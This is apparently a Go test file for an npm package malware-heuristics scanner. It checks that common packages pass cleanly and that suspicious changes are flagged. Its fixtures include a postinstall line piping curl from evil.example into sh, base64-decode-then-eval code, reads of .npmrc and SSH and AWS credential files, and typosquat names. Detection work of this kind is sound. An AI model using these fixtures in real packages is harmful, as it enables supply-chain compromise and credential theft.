package npmheur

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"strings"
	"testing"

	"github.com/BlackWebWolf/yardlock/internal/core"
)

func findings(v core.ScanVerdict, id string) []core.Finding {
	var out []core.Finding
	for _, f := range v.Findings {
		if f.ID == id {
			out = append(out, f)
		}
	}
	return out
}

// Mainstream packages that used to warn; each must now pass with nothing above low.
func TestMainstreamFalsePositives(t *testing.T) {
	minified := "!function(){var b=util.base64.decode(s);" + strings.Repeat("a.b=c;", 200) + "return Function(i)()}();\n"
	cases := []struct {
		name, pkg string
		prev      []entry // nil = no previous version
		files     []entry
	}{
		{name: "@types scope", pkg: "@types/express"},
		{name: "@types short name", pkg: "@types/ms"},
		{name: "@types qs", pkg: "@types/qs"},
		{name: "@types hyphenated", pkg: "@types/body-parser"},
		{name: "@types scoped mapping", pkg: "@types/babel__core"},
		{name: "popular neighbour", pkg: "safer-buffer"},
		{name: "separator neighbour", pkg: "object.assign"},
		{name: "declaration files", pkg: "@types/node", files: []entry{
			{"package/util.d.ts", "     * const npmrc = fs.readFileSync('~/.npmrc');\n * exec(Buffer.from(s, 'base64'))\n"},
			{"package/process.d.ts", "  readFile(path: '.env'): void;\n  eval(code: string): any;\n  env: ProcessEnv;\n"},
			{"package/child_process.d.mts", "import * as cp from 'node:child_process';\n"},
			{"package/http.d.cts", "import * as net from 'node:net';\n"},
		}},
		{name: "regexp exec near a base64 comment", pkg: "core-js", files: []entry{{"package/modules/esnext.uint8-array.from-hex.js",
			"var NOT_HEX = /[^\\da-f]/i;\nvar exec = uncurryThis(NOT_HEX.exec);\n// https://github.com/tc39/proposal-arraybuffer-base64\n" +
				"if (Uint8Array) $({ target: 'Uint8Array' }, {\n  fromHex: function fromHex(string) {\n" +
				"    if (exec(NOT_HEX, string)) throw new SyntaxError('String should only contain hex characters');\n  }\n});\n"}}},
		{name: "regexp exec near base64 code", pkg: "somepkg", files: []entry{{"package/lib/b64.js",
			"var alphabet = encodings.base64;\nvar m = VALID.exec(input);\n"}}},
		{name: "codegen far from base64 in a bundle", pkg: "protobufjs", files: []entry{{"package/dist/protobuf.min.js", minified}}},
		{name: "non-code files", pkg: "somepkg", files: []entry{
			{"package/index.js.map", `{"sourcesContent":["eval(atob(x)); require('child_process')"]}`},
			{"package/README.md", "eval(atob(x)) reads ~/.npmrc"},
			{"package/notes.markdown", "cat ~/.ssh/id_rsa"},
			{"package/LICENSE", "~/.npmrc eval("},
			{"package/LICENSE.txt", "~/.aws/credentials"},
		}},
		{name: "capabilities already in the previous version", pkg: "express",
			prev: []entry{{"package/lib/application.js", "var http = require('http');\nvar env = process.env;\nconst cp = require('child_process');\n" +
				"fs.readFileSync(home + '/.npmrc')\nvar p = Buffer.from(s, 'base64')\neval(p)\n"}},
			files: []entry{{"package/lib/application.js", "'use strict';\nvar http = require('http');\nvar env = process.env;\n" +
				"const cp = require('child_process');\nfs.readFileSync(home + '/.npmrc')\nvar p = Buffer.from(s, 'base64')\neval(p)\n"}}},
		{name: "bundle rebuilt", pkg: "esbuild",
			prev:  []entry{{"package/dist/main.js", "var x=atob(s);eval(x);" + strings.Repeat("a=1;", 400) + "\n"}},
			files: []entry{{"package/dist/main.js", "var y=atob(t);eval(y);" + strings.Repeat("b=2;", 400) + "\n"}}},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			cfg := Config{}
			if c.prev != nil {
				cfg.Previous = prevOf("1.0.0", tgz(t, append([]entry{manifest(``)}, c.prev...)...))
			}
			v := scan(t, cfg, artifact(c.pkg, "1.0.1", tgz(t, append([]entry{manifest(``)}, c.files...)...)))
			if v.Status != core.VerdictPass {
				t.Fatalf("status %s: %v", v.Status, v.Findings)
			}
			for _, f := range v.Findings {
				if f.Severity > core.SeverityLow {
					t.Errorf("%s %s at %s: %s", f.ID, f.Severity, f.Location, f.Description)
				}
				if c.prev != nil && !strings.HasSuffix(f.ID, ExistingSuffix) {
					t.Errorf("%s not marked as existing", f.ID)
				}
			}
			if c.prev == nil && len(v.Findings) != 0 {
				t.Errorf("findings: %v", v.Findings)
			}
		})
	}
}

func TestMaliciousChangesStillWarn(t *testing.T) {
	base := []entry{manifest(`"test":"jest"`), {"package/index.js", "var https = require('https');\nmodule.exports = 1\n"}}
	cases := []struct {
		name, pkg string
		files     []entry
		want      string
	}{
		{"new install script piping to a shell", "somepkg",
			[]entry{manifest(`"test":"jest","postinstall":"curl -s https://evil.example/x | sh"`)}, "npm-install-script-new"},
		{"new base64 decode then eval", "somepkg",
			[]entry{manifest(`"test":"jest"`), {"package/lib/x.js", "const p = Buffer.from(s, 'base64').toString()\neval(p)\n"}}, "npm-base64-exec"},
		{"new decode and eval inside a bundle", "somepkg",
			[]entry{manifest(`"test":"jest"`), {"package/dist/x.min.js", strings.Repeat("a.b=c;", 300) + "eval(atob(p));" + strings.Repeat("a.b=c;", 300) + "\n"}},
			"npm-base64-exec"},
		{"base64 command through child_process", "somepkg",
			[]entry{manifest(`"test":"jest"`), {"package/lib/x.js", "const { exec } = require('child_process')\nexec(Buffer.from(c, 'base64').toString())\n"}},
			"npm-base64-exec"},
		{"new read of npmrc", "somepkg",
			[]entry{manifest(`"test":"jest"`), {"package/index.js", "var https = require('https');\nmodule.exports = 1\n"},
				{"package/lib/x.js", "const t = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8')\n"}}, "npm-sensitive-file"},
		{"typosquat with an extra letter", "expresss", []entry{manifest(`"test":"jest"`)}, "npm-typosquat"},
		{"typosquat with swapped letters", "lodahs", []entry{manifest(`"test":"jest"`)}, "npm-typosquat"},
		{"typosquat of an @types package", "@typos/react", []entry{manifest(`"test":"jest"`)}, "npm-typosquat"},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			v := scan(t, Config{Previous: prevOf("1.0.0", tgz(t, base...))}, artifact(c.pkg, "1.0.1", tgz(t, c.files...)))
			fs := findings(v, c.want)
			if len(fs) == 0 || fs[0].Severity != core.SeverityHigh || v.Status != core.VerdictWarn {
				t.Fatalf("%s: %s %v", c.want, v.Status, v.Findings)
			}
			if c.want != "npm-typosquat" && !strings.HasPrefix(fs[0].Description, "new in this version") {
				t.Errorf("description %q", fs[0].Description)
			}
		})
	}
}

func TestDeltaGranularity(t *testing.T) {
	old := tgz(t, manifest(``), entry{"package/index.js", "var https = require('https');\nfetch('https://a.example')\n"})
	cur := tgz(t, manifest(``),
		entry{"package/index.js", "var https = require('https');\nfetch('https://b.example/' + token)\n"},
		entry{"package/lib/new.js", "var https = require('https');\n"})
	v := scan(t, Config{Previous: prevOf("1.0.0", old)}, artifact("somepkg", "1.0.1", cur))
	got := map[string]string{}
	for _, f := range v.Findings {
		got[f.Location] = f.ID + " " + f.Severity.String() + " " + f.Description
	}
	want := map[string]string{
		"index.js:1":   "npm-network-existing info present in 1.0.0",
		"index.js:2":   "npm-network medium new in this version, not in 1.0.0",
		"lib/new.js:1": "npm-network medium new in this version, not in 1.0.0",
	}
	if len(got) != len(want) {
		t.Fatalf("%v", got)
	}
	for loc, w := range want {
		if got[loc] != w {
			t.Errorf("%s: %q, want %q", loc, got[loc], w)
		}
	}
	v = scan(t, Config{}, artifact("somepkg", "1.0.1", cur))
	if fs := findings(v, "npm-network"); len(fs) != 3 || fs[0].Description != "no previous approved version to compare against" {
		t.Fatalf("no previous: %v", v.Findings)
	}
	cfg := Config{Previous: prevOf("1.0.0", old), Severities: map[string]core.Severity{RuleNetwork + ExistingSuffix: core.SeverityHigh}}
	if v := scan(t, cfg, artifact("somepkg", "1.0.1", cur)); v.Status != core.VerdictWarn {
		t.Fatalf("existing severity not configurable: %v", v.Findings)
	}
}

func TestExistingHitsDoNotHideNewOnes(t *testing.T) {
	var old strings.Builder
	for i := range maxHits + 2 {
		fmt.Fprintf(&old, "eval(a%d)\n", i)
	}
	cur := old.String() + "eval(payload)\n"
	v := scan(t, Config{Previous: prevOf("1.0.0", tgz(t, manifest(``), entry{"package/a.js", old.String()}))},
		artifact("somepkg", "1.0.1", tgz(t, manifest(``), entry{"package/a.js", cur})))
	if fs := findings(v, "npm-eval"); len(fs) != 1 || fs[0].Location != fmt.Sprintf("a.js:%d", maxHits+3) {
		t.Fatalf("%v", v.Findings)
	}
	if fs := findings(v, "npm-eval-existing"); len(fs) != maxHits {
		t.Fatalf("existing capped at %d: %v", maxHits, v.Findings)
	}
}

func TestScopeConfusionIsNearMatch(t *testing.T) {
	v := scan(t, Config{}, artifact("@testing-library/react", "1.0.0", tgz(t, manifest(``))))
	if ids(v)["npm-typosquat-near"] != core.SeverityMedium || v.Status != core.VerdictPass {
		t.Fatalf("%v", v.Findings)
	}
}

type fakeVersions struct {
	vs    []core.Version
	files map[core.ID][]core.VersionFile
}

func (f fakeVersions) ApprovedVersions(context.Context, core.ID, int) ([]core.Version, error) {
	return f.vs, nil
}

func (f fakeVersions) ListFiles(_ context.Context, id core.ID) ([]core.VersionFile, error) {
	return f.files[id], nil
}

type memBlobs struct {
	core.BlobStore
	data map[core.Digest][]byte
}

func (m memBlobs) Get(_ context.Context, z core.Zone, d core.Digest) (io.ReadCloser, core.BlobInfo, error) {
	b, ok := m.data[d]
	if !ok || z != core.ZoneQuarantine {
		return nil, core.BlobInfo{}, core.ErrNotFound
	}
	return io.NopCloser(bytes.NewReader(b)), core.BlobInfo{Digest: d}, nil
}

func TestCatalogPrevious(t *testing.T) {
	ver := func(id core.ID, name string) core.Version { return core.Version{ID: id, Name: name} }
	store := fakeVersions{
		vs: []core.Version{ver(1, "1.0.0"), ver(2, "1.2.0"), ver(3, "2.0.0"), ver(4, "latest"), ver(5, "1.1.9"), ver(9, "1.5.0")},
		files: map[core.ID][]core.VersionFile{
			2: {{Path: "pkg-1.2.0.tgz", Digest: "sha256:prev"}},
			5: {{Path: "pkg-1.1.9.tgz", Digest: "sha256:old"}},
		},
	}
	loader := CatalogPrevious{Versions: store, Blobs: memBlobs{data: map[core.Digest][]byte{
		"sha256:prev": tgz(t, manifest(`"postinstall":"node a.js"`)),
	}}}
	a := artifact("pkg", "1.5.0", tgz(t, manifest(`"postinstall":"node a.js"`)))
	a.Version.ID = 9
	p, err := loader.Previous(t.Context(), a)
	if err != nil || p == nil || p.Version.Name != "1.2.0" {
		t.Fatalf("previous %+v %v", p, err)
	}
	v := scan(t, Config{Previous: loader}, a)
	if fs := findings(v, "npm-install-script-existing"); len(fs) != 1 || fs[0].Description != "present in 1.2.0: postinstall script: node a.js" {
		t.Fatalf("%v", v.Findings)
	}

	for _, name := range []string{"1.0.0", "not-semver"} {
		a.Version.Name = name
		if p, err := loader.Previous(t.Context(), a); err != nil || p != nil {
			t.Fatalf("%s: %+v %v", name, p, err)
		}
	}

	a.Version.Name = "1.2.0" // previous is 1.1.9, whose blob is gone
	v = scan(t, Config{Previous: loader}, a)
	if v.Status != core.VerdictPass || ids(v)["npm-install-script"] != core.SeverityMedium {
		t.Fatalf("a missing baseline blob must compare against nothing: %s %v", v.Status, v.Findings)
	}
}
